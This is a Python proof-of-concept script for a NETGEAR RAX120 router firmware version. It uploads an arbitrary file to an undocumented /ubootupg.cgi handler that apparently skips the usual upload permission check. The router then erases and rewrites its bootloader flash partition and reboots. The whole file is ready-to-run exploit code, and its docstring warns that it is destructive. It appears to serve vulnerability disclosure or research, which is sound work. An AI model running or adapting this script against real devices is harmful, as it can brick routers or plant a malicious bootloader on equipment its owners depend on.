#!/usr/bin/env python3
"""PoC for NETGEAR RAX120 V1.0.0.84: POST an arbitrary file to the undocumented /ubootupg.cgi.

usage: poc_ubootupg.py <router_host> <admin_user> <admin_password> [payload_file]

DESTRUCTIVE on a real device: the router erases and writes whatever is uploaded to its first
flash partition (mtd0, bootloader area) and then reboots.  Only run on a device you own and
are prepared to recover with a serial console / programmer.

The request carries no "timestamp" form field and no cookie: the ubootupg.cgi handler does
not call the timestamp/permission check that every other POST upload handler calls.
"""
import base64
import hashlib
import http.client
import os
import sys
import uuid


def main():
    if len(sys.argv) < 4:
        print(__doc__)
        return 2
    host, user, pw = sys.argv[1], sys.argv[2], sys.argv[3]
    payload = open(sys.argv[4], "rb").read() if len(sys.argv) > 4 else b"B10-20 PoC - not a bootloader\n" + bytes(range(256)) * 64
    boundary = "----B10-20" + uuid.uuid4().hex[:12]
    body = (("--%s\r\n" % boundary).encode() +
            b'Content-Disposition: form-data; name="mtenFileUBOOT"; filename="uboot.bin"\r\n' +
            b"Content-Type: application/octet-stream\r\n\r\n" + payload +
            ("\r\n--%s--\r\n" % boundary).encode())
    print("payload: %d bytes sha256=%s" % (len(payload), hashlib.sha256(payload).hexdigest()))
    for method in ("GET",):	# first request without credentials: net-cgi answers the 401 challenge
        c = http.client.HTTPConnection(host, timeout=15)
        c.request(method, "/", headers={"Host": host})
        r = c.getresponse()
        r.read()
        print("%s / -> %s %s" % (method, r.status, r.reason))
        c.close()
    c = http.client.HTTPConnection(host, timeout=60)
    c.request("POST", "/ubootupg.cgi", body=body, headers={
        "Host": host,
        "Content-Type": "multipart/form-data; boundary=%s" % boundary,
        "Content-Length": str(len(body)),
        "Authorization": "Basic " + base64.b64encode(("%s:%s" % (user, pw)).encode()).decode(),
    })
    r = c.getresponse()
    data = r.read()
    print("POST /ubootupg.cgi -> %s %s, %d bytes" % (r.status, r.reason, len(data)))
    print(data[:300].decode("utf-8", "replace"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
